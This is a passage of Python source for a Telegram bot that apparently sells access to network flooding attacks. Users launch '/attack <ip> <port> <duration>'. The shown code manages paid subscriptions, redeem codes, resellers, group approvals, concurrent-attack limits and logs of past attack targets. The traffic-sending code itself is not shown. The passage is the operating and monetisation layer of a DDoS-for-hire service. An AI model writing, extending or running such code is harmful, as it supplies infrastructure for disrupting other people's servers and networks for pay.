        await context.bot.send_message(chat_id=chat_id, text="🔧 𝗕𝗼𝘁 𝗶𝘀 𝘂𝗻𝗱𝗲𝗿 𝗺𝗮𝗶𝗻𝘁𝗲𝗻𝗮𝗻𝗰𝗲. 𝗣𝗹𝗲𝗮𝘀𝗲 𝘁𝗿𝘆 𝗮𝗴𝗮𝗶𝗻 𝗹𝗮𝘁𝗲𝗿!")
        return
    
    can_use, reason = await can_use_bot(user_id, chat_id)
    if not can_use:
        if reason == "group_not_approved":
            await context.bot.send_message(chat_id=chat_id, text="❌ 𝗧𝗵𝗶𝘀 𝗴𝗿𝗼𝘂𝗽 𝗶𝘀 𝗻𝗼𝘁 𝗮𝗽𝗽𝗿𝗼𝘃𝗲𝗱 𝘆𝗲𝘁!\n𝗖𝗼𝗻𝘁𝗮𝗰𝘁 @TEAMHARSH09𝗳𝗼𝗿 𝗮𝗽𝗽𝗿𝗼𝘃𝗮𝗹.")
        elif reason == "private_not_allowed":
            await context.bot.send_message(chat_id=chat_id, text="❌ 𝗣𝗿𝗶𝘃𝗮𝘁𝗲 𝗰𝗵𝗮𝘁 𝗶𝘀 𝗻𝗼𝘁 𝗮𝗹𝗹𝗼𝘄𝗲𝗱!\n𝗨𝘀𝗲 /redeem 𝘁𝗼 𝗮𝗰𝘁𝗶𝘃𝗮𝘁𝗲 𝗽𝗮𝗶𝗱 𝗮𝗰𝗰𝗲𝘀𝘀.")
        return

    if user_id == ADMIN_USER_ID:
        help_text = (
            "💡 𝗔𝗱𝗺𝗶𝗻 𝗖𝗼𝗺𝗺𝗮𝗻𝗱𝘀:\n\n"
            "🔸 /add <user_id> <time> - 𝗔𝗱𝗱 𝗽𝗮𝗶𝗱 𝘂𝘀𝗲𝗿 (1d, 12h, 30m)\n"
            "🔸 /remove <user_id> - 𝗥𝗲𝗺𝗼𝘃𝗲 𝘂𝘀𝗲𝗿\n"
            "🔸 /users - 𝗟𝗶𝘀𝘁 𝗽𝗮𝗶𝗱 𝘂𝘀𝗲𝗿𝘀\n"
            "🔸 /gen <name> <max_users> <time> [code] - 𝗚𝗲𝗻𝗲𝗿𝗮𝘁𝗲 𝗿𝗲𝗱𝗲𝗲𝗺 𝗰𝗼𝗱𝗲\n"
            "🔸 /redeem <code> - 𝗥𝗲𝗱𝗲𝗲𝗺 𝗰𝗼𝗱𝗲\n"
            "🔸 /delete_code <code> - 𝗗𝗲𝗹𝗲𝘁𝗲 𝗰𝗼𝗱𝗲\n"
            "🔸 /list_codes - 𝗟𝗶𝘀𝘁 𝗰𝗼𝗱𝗲𝘀\n"
            "🔸 /all_delete_code - 𝗗𝗲𝗹𝗲𝘁𝗲 𝗮𝗹𝗹 𝗰𝗼𝗱𝗲𝘀 🔥\n"
            "🔸 /all_remove - 𝗥𝗲𝗺𝗼𝘃𝗲 𝗮𝗹𝗹 𝗽𝗮𝗶𝗱 𝘂𝘀𝗲𝗿𝘀 💀\n"
            "🔸 /grp <group_id> - 𝗔𝗽𝗽𝗿𝗼𝘃𝗲 𝗴𝗿𝗼𝘂𝗽\n"
            "🔸 /revoke <group_id> - 𝗥𝗲𝘃𝗼𝗸𝗲 𝗴𝗿𝗼𝘂𝗽\n"
            "🔸 /groups - 𝗟𝗶𝘀𝘁 𝗮𝗽𝗽𝗿𝗼𝘃𝗲𝗱 𝗴𝗿𝗼𝘂𝗽𝘀\n"
            "🔸 /setgroupduration <group_id> <sec> - 𝗦𝗲𝘁 𝗴𝗿𝗼𝘂𝗽 𝗺𝗮𝘅 𝘁𝗶𝗺𝗲\n"
            "🔸 /concurrent <group_id> <max> [paid_max] - 𝗦𝗲𝘁 𝗰𝗼𝗻𝗰𝘂𝗿𝗿𝗲𝗻𝘁 𝗹𝗶𝗺𝗶𝘁\n"
            "🔸 /broadcast <message> - 𝗕𝗿𝗼𝗮𝗱𝗰𝗮𝘀𝘁 𝘁𝗼 𝗮𝗹𝗹 𝗰𝗵𝗮𝘁𝘀\n"
            "🔸 /maintenance <enable/disable> - 𝗧𝘂𝗿𝗻 𝗼𝗻/𝗼𝗳𝗳 𝗺𝗮𝗶𝗻𝘁𝗲𝗻𝗮𝗻𝗰𝗲 𝗺𝗼𝗱𝗲\n"
            "🔸 /ban <user_id/@username> - 𝗕𝗮𝗻 𝗮 𝘂𝘀𝗲𝗿 𝗳𝗿𝗼𝗺 𝘂𝘀𝗶𝗻𝗴 𝗯𝗼𝘁\n"
            "🔸 /unban <user_id/@username> - 𝗨𝗻𝗯𝗮𝗻 𝗮 𝘂𝘀𝗲𝗿\n"
            "🔸 /bannedusers - 𝗟𝗶𝘀𝘁 𝗮𝗹𝗹 𝗯𝗮𝗻𝗻𝗲𝗱 𝘂𝘀𝗲𝗿𝘀\n"
            "🔸 /status - 𝗔𝗣𝗜 𝗵𝗲𝗮𝗹𝘁𝗵\n"
            "🔸 /running - 𝗔𝗰𝘁𝗶𝘃𝗲 𝗮𝘁𝘁𝗮𝗰𝗸𝘀\n"
            "🔸 /stats - 𝗕𝗼𝘁 𝘀𝘁𝗮𝘁𝘀 (uptime, CPU, RAM)\n"
            "🔸 /blockedports - 𝗦𝗵𝗼𝘄 𝗯𝗹𝗼𝗰𝗸𝗲𝗱 𝗽𝗼𝗿𝘁𝘀\n"
            "🔸 /blockport <port> - 𝗕𝗹𝗼𝗰𝗸 𝗮 𝗽𝗼𝗿𝘁\n"
            "🔸 /unblockport <port> - 𝗨𝗻𝗯𝗹𝗼𝗰𝗸 𝗮 𝗽𝗼𝗿𝘁\n"
            "🔸 /blockip <ip> - 𝗕𝗹𝗼𝗰𝗸 𝗮𝗻 𝗜𝗣 𝗮𝗱𝗱𝗿𝗲𝘀𝘀\n"
            "🔸 /unblockip <ip> - 𝗨𝗻𝗯𝗹𝗼𝗰𝗸 𝗮𝗻 𝗜𝗣 𝗮𝗱𝗱𝗿𝗲𝘀𝘀\n"
            "🔸 /blockedips - 𝗟𝗶𝘀𝘁 𝗯𝗹𝗼𝗰𝗸𝗲𝗱 𝗜𝗣𝘀\n"
            "🔸 /reselling <add/remove> <user_id> - 𝗠𝗮𝗻𝗮𝗴𝗲 𝗿𝗲𝘀𝗲𝗹𝗹𝗲𝗿𝘀\n"
            "🔸 /resellers - 𝗟𝗶𝘀𝘁 𝗮𝗹𝗹 𝗿𝗲𝘀𝗲𝗹𝗹𝗲𝗿𝘀\n"
            "🔸 /addchannel <channel_id> - 𝗔𝗱𝗱 𝗰𝗵𝗮𝗻𝗻𝗲𝗹 𝘁𝗼 𝗿𝗲𝗾𝘂𝗶𝗿𝗲𝗺𝗲𝗻𝘁\n"
            "🔸 /removechannel <channel_id> - 𝗥𝗲𝗺𝗼𝘃𝗲 𝗰𝗵𝗮𝗻𝗻𝗲𝗹 𝗳𝗿𝗼𝗺 𝗿𝗲𝗾𝘂𝗶𝗿𝗲𝗺𝗲𝗻𝘁\n"
            "🔸 /channels - 𝗟𝗶𝘀𝘁 𝗮𝗹𝗹 𝗿𝗲𝗾𝘂𝗶𝗿𝗲𝗱 𝗰𝗵𝗮𝗻𝗻𝗲𝗹𝘀\n\n"
            "🔸 /attack <ip> <port> <duration> - 𝗟𝗮𝘂𝗻𝗰𝗵 𝗮𝘁𝘁𝗮𝗰𝗸 𝗼𝗻 𝘁𝗮𝗿𝗴𝗲𝘁 (max {PAID_USER_MAX_DURATION}s)\n\n"
            "🌟 𝗨𝘀𝗲𝗿 𝗖𝗼𝗺𝗺𝗮𝗻𝗱𝘀:\n\n"
            "🔸 /start - 𝗦𝘁𝗮𝗿𝘁 𝘁𝗵𝗲 𝗯𝗼𝘁\n"
            "🔸 /attack <ip> <port> <duration> - 𝗟𝗮𝘂𝗻𝗰𝗵 𝗮𝘁𝘁𝗮𝗰𝗸 𝗼𝗻 𝘁𝗮𝗿𝗴𝗲𝘁 (max {PAID_USER_MAX_DURATION}s)\n"
            "🔸 /myattacks - 𝗖𝗵𝗲𝗰𝗸 𝘆𝗼𝘂𝗿 𝗮𝗰𝘁𝗶𝘃𝗲 𝗮𝘁𝘁𝗮𝗰𝗸𝘀\n"
            "🔸 /blockedports - 𝗦𝗵𝗼𝘄 𝗯𝗹𝗼𝗰𝗸𝗲𝗱 𝗽𝗼𝗿𝘁𝘀\n"
            "🔸 /redeem <code> - 𝗥𝗲𝗱𝗲𝗲𝗺 𝗽𝗮𝗶𝗱 𝗰𝗼𝗱𝗲\n"
            "🔸 /stats - 𝗩𝗶𝗲𝘄 𝗯𝗼𝘁 𝘀𝘁𝗮𝘁𝗶𝘀𝘁𝗶𝗰𝘀\n\n"
            f"{get_user_active_count_text(user_id, chat_id)}\n"
            f"{get_server_status_text()}\n\n"
            "⚠️ 𝗠𝗮𝘅 2 𝗮𝘁𝘁𝗮𝗰𝗸𝘀 𝗮𝘁 𝗮 𝘁𝗶𝗺𝗲 𝗴𝗹𝗼𝗯𝗮𝗹𝗹𝘆!"
        )
    else:
        help_text = (
            "🌟 𝗔𝘃𝗮𝗶𝗹𝗮𝗯𝗹𝗲 𝗖𝗼𝗺𝗺𝗮𝗻𝗱𝘀: 🌟\n\n"
            "🔸 /start - 𝗦𝘁𝗮𝗿𝘁 𝘁𝗵𝗲 𝗯𝗼𝘁\n"
            f"🔸 /attack <ip> <port> <duration> - 𝗟𝗮𝘂𝗻𝗰𝗵 𝗮𝘁𝘁𝗮𝗰𝗸 𝗼𝗻 𝘁𝗮𝗿𝗴𝗲𝘁 (max {PAID_USER_MAX_DURATION}s)\n"
            "🔸 /myattacks - 𝗖𝗵𝗲𝗰𝗸 𝘆𝗼𝘂𝗿 𝗮𝗰𝘁𝗶𝘃𝗲 𝗮𝘁𝘁𝗮𝗰𝗸𝘀\n"
            "🔸 /blockedports - 𝗦𝗵𝗼𝘄 𝗯𝗹𝗼𝗰𝗸𝗲𝗱 𝗽𝗼𝗿𝘁𝘀\n"
            "🔸 /redeem <code> - 𝗥𝗲𝗱𝗲𝗲𝗺 𝗽𝗮𝗶𝗱 𝗰𝗼𝗱𝗲\n"
            "🔸 /stats - 𝗩𝗶𝗲𝘄 𝗯𝗼𝘁 𝘀𝘁𝗮𝘁𝗶𝘀𝘁𝗶𝗰𝘀\n\n"
            f"{get_user_active_count_text(user_id, chat_id)}\n"
            f"{get_server_status_text()}\n\n"
            "⚠️ 𝗠𝗮𝘅 2 𝗮𝘁𝘁𝗮𝗰𝗸𝘀 𝗮𝘁 𝗮 𝘁𝗶𝗺𝗲 𝗴𝗹𝗼𝗯𝗮𝗹𝗹𝘆!\n"
            "💎 𝗣𝗮𝗶𝗱 𝘂𝘀𝗲𝗿𝘀 𝗴𝗲𝘁 𝗵𝗶𝗴𝗵𝗲𝗿 𝗰𝗼𝗻𝗰𝘂𝗿𝗿𝗲𝗻𝘁 𝗹𝗶𝗺𝗶𝘁𝘀"
        )
    await context.bot.send_message(chat_id=update.effective_chat.id, text=help_text)

async def myattacks(update: Update, context: CallbackContext):
    user_id = update.effective_user.id
    chat_id = update.effective_chat.id
    
    if is_user_banned(user_id):
        await context.bot.send_message(chat_id=chat_id, text="❌ 𝗬𝗼𝘂 𝗮𝗿𝗲 𝗯𝗮𝗻𝗻𝗲𝗱 𝗳𝗿𝗼𝗺 𝘂𝘀𝗶𝗻𝗴 𝘁𝗵𝗶𝘀 𝗯𝗼𝘁!")
        return
    
    if is_maintenance_mode() and user_id != ADMIN_USER_ID:
        await context.bot.send_message(chat_id=chat_id, text="🔧 𝗕𝗼𝘁 𝗶𝘀 𝘂𝗻𝗱𝗲𝗿 𝗺𝗮𝗶𝗻𝘁𝗲𝗻𝗮𝗻𝗰𝗲. 𝗣𝗹𝗲𝗮𝘀𝗲 𝘁𝗿𝘆 𝗮𝗴𝗮𝗶𝗻 𝗹𝗮𝘁𝗲𝗿!")
        return
    
    can_use, reason = await can_use_bot(user_id, chat_id)
    if not can_use:
        if reason == "group_not_approved":
            await context.bot.send_message(chat_id=chat_id, text="❌ 𝗧𝗵𝗶𝘀 𝗴𝗿𝗼𝘂𝗽 𝗶𝘀 𝗻𝗼𝘁 𝗮𝗽𝗽𝗿𝗼𝘃𝗲𝗱!")
        elif reason == "private_not_allowed":
            await context.bot.send_message(chat_id=chat_id, text="❌ 𝗣𝗿𝗶𝘃𝗮𝘁𝗲 𝗰𝗵𝗮𝘁 𝗶𝘀 𝗻𝗼𝘁 𝗮𝗹𝗹𝗼𝘄𝗲𝗱!")
        return
    
    active_count = await get_user_active_attack_count(user_id)
    max_concurrent = get_user_max_concurrent(user_id, chat_id)
    
    if active_count > 0:
        message = f"⚠️ 𝗔𝗰𝘁𝗶𝘃𝗲 𝗔𝘁𝘁𝗮𝗰𝗸𝘀\n\n𝗔𝗰𝘁𝗶𝘃𝗲: {active_count}/{max_concurrent}\n\n"
        current_time = get_current_time().timestamp()
        if user_id in active_attacks:
            for attack in active_attacks[user_id]:
                if attack['end_time'] > current_time:
                    remaining = int(attack['end_time'] - current_time)
                    message += f"• {attack['server']}: {remaining}s 𝗿𝗲𝗺𝗮𝗶𝗻𝗶𝗻𝗴\n"
        message += f"\n⚠️ 𝗣𝗹𝗲𝗮𝘀𝗲 𝘄𝗮𝗶𝘁 𝗳𝗼𝗿 𝗮𝘁𝘁𝗮𝗰𝗸𝘀 𝘁𝗼 𝗳𝗶𝗻𝗶𝘀𝗵!"
    else:
        recent_attacks = list(attacks_collection.find({"user_id": user_id}).sort("timestamp", -1).limit(5))
        if recent_attacks:
            message = "📜 𝗥𝗲𝗰𝗲𝗻𝘁 𝗔𝘁𝘁𝗮𝗰𝗸𝘀:\n\n"
            for attack in recent_attacks[:5]:
                status_icon = "✅" if attack.get('status') == "success" else "❌"
                message += f"{status_icon} {attack['ip']}:{attack['port']} - {attack['duration']}s\n"
        else:
            message = "📭 𝗡𝗼 𝗮𝘁𝘁𝗮𝗰𝗸𝘀 𝗳𝗼𝘂𝗻𝗱!"
    
    await context.bot.send_message(chat_id=chat_id, text=message)

async def add_user(update: Update, context: CallbackContext):
    user_id = update.effective_user.id
    
    if not (user_id == ADMIN_USER_ID or is_reseller(user_id)):
        await context.bot.send_message(chat_id=update.effective_chat.id, text="❌ 𝗬𝗼𝘂 𝗮𝗿𝗲 𝗻𝗼𝘁 𝗮𝘂𝘁𝗵𝗼𝗿𝗶𝘇𝗲𝗱 𝘁𝗼 𝗮𝗱𝗱 𝘂𝘀𝗲𝗿𝘀!")
        return

    if len(context.args) != 2:
        await context.bot.send_message(chat_id=update.effective_chat.id, text="⚠️ 𝗨𝘀𝗮𝗴𝗲: /add <user_id> <time>\n𝗘𝘅𝗮𝗺𝗽𝗹𝗲𝘀:\n/add 6793877235 30d\n/add 6793877235 12h\n/add 6793877235 45m")
        return

    try:
        target_user_id = int(context.args[0])
        time_str = context.args[1]
        total_seconds = parse_time(time_str)
        
        if total_seconds <= 0:
            await context.bot.send_message(chat_id=update.effective_chat.id, text="❌ 𝗜𝗻𝘃𝗮𝗹𝗶𝗱 𝘁𝗶𝗺𝗲! 𝗨𝘀𝗲 1d, 12h, 30m")
            return
            
    except ValueError:
        await context.bot.send_message(chat_id=update.effective_chat.id, text="❌ 𝗜𝗻𝘃𝗮𝗹𝗶𝗱 𝗶𝗻𝗽𝘂𝘁! 𝗨𝘀𝗲: /add <user_id> <time>\n𝗘𝘅𝗮𝗺𝗽𝗹𝗲: /add 6793877235 30d")
        return

    expiry_date = datetime.now(timezone.utc) + timedelta(seconds=total_seconds)
    formatted_time = format_time(total_seconds)

    users_collection.update_one(
        {"user_id": target_user_id},
        {"$set": {"expiry_date": expiry_date}},
        upsert=True
    )

    await context.bot.send_message(chat_id=update.effective_chat.id, text=f"✅ 𝗨𝘀𝗲𝗿 `{target_user_id}` 𝗮𝗱𝗱𝗲𝗱 𝗳𝗼𝗿 {formatted_time}!\n⚡ 𝗠𝗮𝘅: {PAID_USER_MAX_DURATION}s\n⚡ 𝗖𝗼𝗻𝗰𝘂𝗿𝗿𝗲𝗻𝘁: {PAID_USER_MAX_CONCURRENT} 𝗮𝘁𝘁𝗮𝗰𝗸𝘀", parse_mode='Markdown')
    
    try:
        await context.bot.send_message(
            chat_id=target_user_id,
            text=f"✅ 𝗣𝗮𝗶𝗱 𝗔𝗰𝗰𝗲𝘀𝘀 𝗚𝗿𝗮𝗻𝘁𝗲𝗱 𝗳𝗼𝗿 {formatted_time}!\n⚡ 𝗠𝗮𝘅 𝗱𝘂𝗿𝗮𝘁𝗶𝗼𝗻: {PAID_USER_MAX_DURATION}s\n⚡ 𝗖𝗮𝗻 𝗿𝘂𝗻 {PAID_USER_MAX_CONCURRENT} 𝗮𝘁𝘁𝗮𝗰𝗸𝘀 𝗮𝘁 𝗼𝗻𝗰𝗲"
        )
    except:
        pass

async def remove_user(update: Update, context: CallbackContext):
    user_id = update.effective_user.id
    
    if not (user_id == ADMIN_USER_ID or is_reseller(user_id)):
        await context.bot.send_message(chat_id=update.effective_chat.id, text="❌ 𝗬𝗼𝘂 𝗮𝗿𝗲 𝗻𝗼𝘁 𝗮𝘂𝘁𝗵𝗼𝗿𝗶𝘇𝗲𝗱!")
        return

    if len(context.args) != 1:
        await context.bot.send_message(chat_id=update.effective_chat.id, text="⚠️ 𝗨𝘀𝗮𝗴𝗲: /remove <user_id>")
        return

    try:
        target_user_id = int(context.args[0])
    except ValueError:
        await context.bot.send_message(chat_id=update.effective_chat.id, text="❌ 𝗜𝗻𝘃𝗮𝗹𝗶𝗱 𝘂𝘀𝗲𝗿 𝗜𝗗!")
        return

    users_collection.delete_one({"user_id": target_user_id})
    await context.bot.send_message(chat_id=update.effective_chat.id, text=f"✅ 𝗨𝘀𝗲𝗿 `{target_user_id}` 𝗿𝗲𝗺𝗼𝘃𝗲𝗱", parse_mode='Markdown')

async def all_remove_command(update: Update, context: CallbackContext):
    user_id = update.effective_user.id
    
    if user_id != ADMIN_USER_ID:
        await context.bot.send_message(chat_id=update.effective_chat.id, text="❌ 𝗢𝗻𝗹𝘆 𝘁𝗵𝗲 𝗼𝘄𝗻𝗲𝗿 𝗰𝗮𝗻 𝘂𝘀𝗲 𝘁𝗵𝗶𝘀! 💀")
        return
    
    result = users_collection.delete_many({"user_id": {"$ne": ADMIN_USER_ID}})
    
    await context.bot.send_message(
        chat_id=update.effective_chat.id, 
        text=f"💀 𝗔𝗹𝗹 𝗽𝗮𝗶𝗱 𝘂𝘀𝗲𝗿𝘀 𝗿𝗲𝗺𝗼𝘃𝗲𝗱!\n\n🗑️ 𝗗𝗲𝗹𝗲𝘁𝗲𝗱: {result.deleted_count} 𝘂𝘀𝗲𝗿𝘀\n🔥 𝗦𝘆𝘀𝘁𝗲𝗺 𝗰𝗹𝗲𝗮𝗿𝗲𝗱!"
    )

async def list_users(update: Update, context: CallbackContext):
    user_id = update.effective_user.id
    
    if not (user_id == ADMIN_USER_ID or is_reseller(user_id)):
        await context.bot.send_message(chat_id=update.effective_chat.id, text="❌ 𝗬𝗼𝘂 𝗮𝗿𝗲 𝗻𝗼𝘁 𝗮𝘂𝘁𝗵𝗼𝗿𝗶𝘇𝗲𝗱!")
        return

    users = users_collection.find()
    message = "👥 𝗣𝗮𝗶𝗱 𝗨𝘀𝗲𝗿𝘀:\n\n"
    count = 0
    for user in users:
        uid = user.get('user_id', 'Unknown')
        expiry = user.get('expiry_date')
        if expiry:
            if expiry.tzinfo is None:
                expiry = expiry.replace(tzinfo=timezone.utc)
            if expiry > get_current_time():
                message += f"• `{uid}` - 𝗘𝘅𝗽𝗶𝗿𝗲𝘀: {expiry.strftime('%Y-%m-%d')}\n"
                count += 1
    if count == 0:
        message = "📭 𝗡𝗼 𝗽𝗮𝗶𝗱 𝘂𝘀𝗲𝗿𝘀"
    await context.bot.send_message(chat_id=update.effective_chat.id, text=message, parse_mode='Markdown')

async def delete_code(update: Update, context: CallbackContext):
    user_id = update.effective_user.id
    
    if not (user_id == ADMIN_USER_ID or is_reseller(user_id)):
        await context.bot.send_message(chat_id=update.effective_chat.id, text="❌ 𝗬𝗼𝘂 𝗮𝗿𝗲 𝗻𝗼𝘁 𝗮𝘂𝘁𝗵𝗼𝗿𝗶𝘇𝗲𝗱!")
        return

    if len(context.args) != 1:
        await context.bot.send_message(chat_id=update.effective_chat.id, text="⚠️ 𝗨𝘀𝗮𝗴𝗲: /delete_code <code>")
        return

    code = context.args[0].upper()
    result = redeem_codes_collection.delete_one({"code": code})
    
    if result.deleted_count > 0:
        await context.bot.send_message(chat_id=update.effective_chat.id, text=f"✅ 𝗖𝗼𝗱𝗲 `{code}` 𝗱𝗲𝗹𝗲𝘁𝗲𝗱", parse_mode='Markdown')
    else:
        await context.bot.send_message(chat_id=update.effective_chat.id, text=f"❌ 𝗖𝗼𝗱𝗲 `{code}` 𝗻𝗼𝘁 𝗳𝗼𝘂𝗻𝗱", parse_mode='Markdown')

async def all_delete_code_command(update: Update, context: CallbackContext):
    user_id = update.effective_user.id
    
    if user_id != ADMIN_USER_ID:
        await context.bot.send_message(chat_id=update.effective_chat.id, text="❌ 𝗢𝗻𝗹𝘆 𝘁𝗵𝗲 𝗼𝘄𝗻𝗲𝗿 𝗰𝗮𝗻 𝘂𝘀𝗲 𝘁𝗵𝗶𝘀! 💀")
        return
    
    result = redeem_codes_collection.delete_many({})
    
    await context.bot.send_message(
        chat_id=update.effective_chat.id, 
        text=f"💀 𝗔𝗹𝗹 𝗰𝗼𝗱𝗲𝘀 𝗱𝗲𝗹𝗲𝘁𝗲𝗱!\n\n🗑️ 𝗗𝗲𝗹𝗲𝘁𝗲𝗱: {result.deleted_count} 𝗰𝗼𝗱𝗲𝘀\n🔥 𝗦𝘆𝘀𝘁𝗲𝗺 𝗰𝗹𝗲𝗮𝗿𝗲𝗱!"
    )

async def list_codes(update: Update, context: CallbackContext):
    user_id = update.effective_user.id
    
    if not (user_id == ADMIN_USER_ID or is_reseller(user_id)):
        await context.bot.send_message(
            chat_id=update.effective_chat.id,
            text="❌ 𝗬𝗼𝘂 𝗮𝗿𝗲 𝗻𝗼𝘁 𝗮𝘂𝘁𝗵𝗼𝗿𝗶𝘇𝗲𝗱!"
        )
        return

    codes = list(redeem_codes_collection.find().sort("created_at", -1))

    message = "🎟️ 𝗖𝗼𝗱𝗲𝘀:\n\n"
    count = 0

    for code in codes:
        code_text = code.get('code', 'Unknown')
        code_name = code.get('code_name', 'N/A')
        time_val = code.get('time', '?')
        used = code.get('redeem_count', 0)
        max_uses = code.get('max_uses', 1)

        status = "✅" if used < max_uses else "❌"

        message += (
            f"{status} **{code_name}**\n"
            f"   🔑 `{code_text}`\n"
            f"   ⏰ {time_val} | 👥 {used}/{max_uses}\n\n"
        )

        count += 1

        if count >= 20:
            remaining = len(codes) - 20

            if remaining > 0:
                message += f"\n📌 𝗮𝗻𝗱 {remaining} 𝗺𝗼𝗿𝗲 𝗰𝗼𝗱𝗲𝘀..."

            break

    if count == 0:
        message = "📭 𝗡𝗼 𝗰𝗼𝗱𝗲𝘀 𝗳𝗼𝘂𝗻𝗱"

    await context.bot.send_message(
        chat_id=update.effective_chat.id,
        text=message,
        parse_mode='Markdown'
    )

async def approve_group(update: Update, context: CallbackContext):
    user_id = update.effective_user.id
    if user_id != ADMIN_USER_ID:
        return

    if len(context.args) != 1:
        await context.bot.send_message(chat_id=update.effective_chat.id, text="⚠️ 𝗨𝘀𝗮𝗴𝗲: /grp <group_id>\n𝗘𝘅𝗮𝗺𝗽𝗹𝗲: /grp -1001234567890")
        return

    try:
        group_id = int(context.args[0])
        
        if await is_group_approved(group_id):
            await context.bot.send_message(chat_id=update.effective_chat.id, text=f"⚠️ 𝗚𝗿𝗼𝘂𝗽 𝗮𝗹𝗿𝗲𝗮𝗱𝘆 𝗮𝗽𝗽𝗿𝗼𝘃𝗲𝗱")
            return
        
        groups_collection.insert_one({
            "group_id": group_id,
            "approved_by": user_id,
            "approved_at": datetime.now(timezone.utc),
            "max_duration": GROUP_USER_MAX_DURATION,
            "max_concurrent": 1,
            "paid_concurrent": 4
        })
        
        group_concurrent_settings[group_id] = {"max_concurrent": 1, "paid_concurrent": 4}
        
        await context.bot.send_message(chat_id=update.effective_chat.id, text=f"✅ 𝗚𝗿𝗼𝘂𝗽 `{group_id}` 𝗮𝗽𝗽𝗿𝗼𝘃𝗲𝗱!\n⚡ 𝗠𝗮𝘅: {GROUP_USER_MAX_DURATION}s\n⚡ 𝗙𝗿𝗲𝗲 𝘂𝘀𝗲𝗿𝘀: 1 𝗮𝘁𝘁𝗮𝗰𝗸\n⚡ 𝗣𝗮𝗶𝗱 𝘂𝘀𝗲𝗿𝘀: 4 𝗮𝘁𝘁𝗮𝗰𝗸𝘀", parse_mode='Markdown')
        
        try:
            await context.bot.send_message(chat_id=group_id, text=f"✅ 𝗚𝗿𝗼𝘂𝗽 𝗮𝗽𝗽𝗿𝗼𝘃𝗲𝗱!\n⚡ 𝗠𝗮𝘅 𝗮𝘁𝘁𝗮𝗰𝗸: {GROUP_USER_MAX_DURATION}s")
        except:
            pass
    except:
        await context.bot.send_message(chat_id=update.effective_chat.id, text="❌ 𝗜𝗻𝘃𝗮𝗹𝗶𝗱 𝗴𝗿𝗼𝘂𝗽 𝗜𝗗")

async def revoke_group(update: Update, context: CallbackContext):
    user_id = update.effective_user.id
    if user_id != ADMIN_USER_ID:
        return

    if len(context.args) != 1:
        await context.bot.send_message(chat_id=update.effective_chat.id, text="⚠️ 𝗨𝘀𝗮𝗴𝗲: /revoke <group_id>")
        return

    try:
        group_id = int(context.args[0])
        result = groups_collection.delete_one({"group_id": group_id})
        if result.deleted_count > 0:
            if group_id in group_concurrent_settings:
                del group_concurrent_settings[group_id]
            await context.bot.send_message(chat_id=update.effective_chat.id, text=f"✅ 𝗚𝗿𝗼𝘂𝗽 `{group_id}` 𝗿𝗲𝘃𝗼𝗸𝗲𝗱", parse_mode='Markdown')
    except:
        pass

async def list_groups(update: Update, context: CallbackContext):
    user_id = update.effective_user.id
    if user_id != ADMIN_USER_ID:
        return

    groups = groups_collection.find()
    message = "📋 𝗔𝗽𝗽𝗿𝗼𝘃𝗲𝗱 𝗚𝗿𝗼𝘂𝗽𝘀:\n\n"
    count = 0
    for group in groups:
        max_dur = group.get('max_duration', GROUP_USER_MAX_DURATION)
        max_conc = group.get('max_concurrent', 1)
        paid_conc = group.get('paid_concurrent', 4)
        message += f"• `{group['group_id']}`\n   ⚡ 𝗠𝗮𝘅: {max_dur}s | 𝗙𝗿𝗲𝗲: {max_conc} | 𝗣𝗮𝗶𝗱: {paid_conc}\n"
        count += 1
    
    if count == 0:
        message = "📭 𝗡𝗼 𝗮𝗽𝗽𝗿𝗼𝘃𝗲𝗱 𝗴𝗿𝗼𝘂𝗽𝘀"
    
    await context.bot.send_message(chat_id=update.effective_chat.id, text=message, parse_mode='Markdown')

async def set_group_duration(update: Update, context: CallbackContext):
    user_id = update.effective_user.id
    if user_id != ADMIN_USER_ID:
        return

    if len(context.args) != 2:
        await context.bot.send_message(chat_id=update.effective_chat.id, text="⚠️ 𝗨𝘀𝗮𝗴𝗲: /setgroupduration <group_id> <seconds>")
        return

    try:
        group_id = int(context.args[0])
        duration = int(context.args[1])
        
        if duration < 1 or duration > PAID_USER_MAX_DURATION:
            await context.bot.send_message(chat_id=update.effective_chat.id, text=f"❌ 𝗗𝘂𝗿𝗮𝘁𝗶𝗼𝗻 𝗺𝘂𝘀𝘁 𝗯𝗲 1-{PAID_USER_MAX_DURATION}")
            return
        
        if not await is_group_approved(group_id):
            await context.bot.send_message(chat_id=update.effective_chat.id, text=f"⚠️ 𝗚𝗿𝗼𝘂𝗽 𝗻𝗼𝘁 𝗮𝗽𝗽𝗿𝗼𝘃𝗲𝗱")
            return
        
        if await set_group_max_duration(group_id, duration):
            await context.bot.send_message(chat_id=update.effective_chat.id, text=f"✅ 𝗚𝗿𝗼𝘂𝗽 `{group_id}` 𝗺𝗮𝘅 𝘀𝗲𝘁 𝘁𝗼 {duration}s", parse_mode='Markdown')
    except:
        await context.bot.send_message(chat_id=update.effective_chat.id, text="❌ 𝗜𝗻𝘃𝗮𝗹𝗶𝗱 𝗶𝗻𝗽𝘂𝘁")

async def concurrent_command(update: Update, context: CallbackContext):
    user_id = update.effective_user.id
    if user_id != ADMIN_USER_ID:
        await context.bot.send_message(chat_id=update.effective_chat.id, text="❌ 𝗢𝗻𝗹𝘆 𝘁𝗵𝗲 𝗼𝘄𝗻𝗲𝗿 𝗰𝗮𝗻 𝘂𝘀𝗲 𝘁𝗵𝗶𝘀!")
        return

    if len(context.args) < 2:
        await context.bot.send_message(
            chat_id=update.effective_chat.id,
            text="⚠️ 𝗨𝘀𝗮𝗴𝗲: /concurrent <group_id> <free_users_max> [paid_users_max]\n\n"
                 "𝗘𝘅𝗮𝗺𝗽𝗹𝗲𝘀:\n"
                 "/concurrent -123456789 1 4\n"
                 "   → 𝗙𝗿𝗲𝗲 𝘂𝘀𝗲𝗿𝘀: 1 𝗮𝘁𝘁𝗮𝗰𝗸, 𝗣𝗮𝗶𝗱 𝘂𝘀𝗲𝗿𝘀: 4 𝗮𝘁𝘁𝗮𝗰𝗸𝘀\n\n"
                 "/concurrent -123456789 2\n"
                 "   → 𝗕𝗼𝘁𝗵 𝗳𝗿𝗲𝗲 𝗮𝗻𝗱 𝗽𝗮𝗶𝗱: 2 𝗮𝘁𝘁𝗮𝗰𝗸𝘀"
        )
        return

    try:
        group_id = int(context.args[0])
        free_max = int(context.args[1])
        paid_max = int(context.args[2]) if len(context.args) > 2 else free_max
        
        if free_max < 1 or free_max > 4:
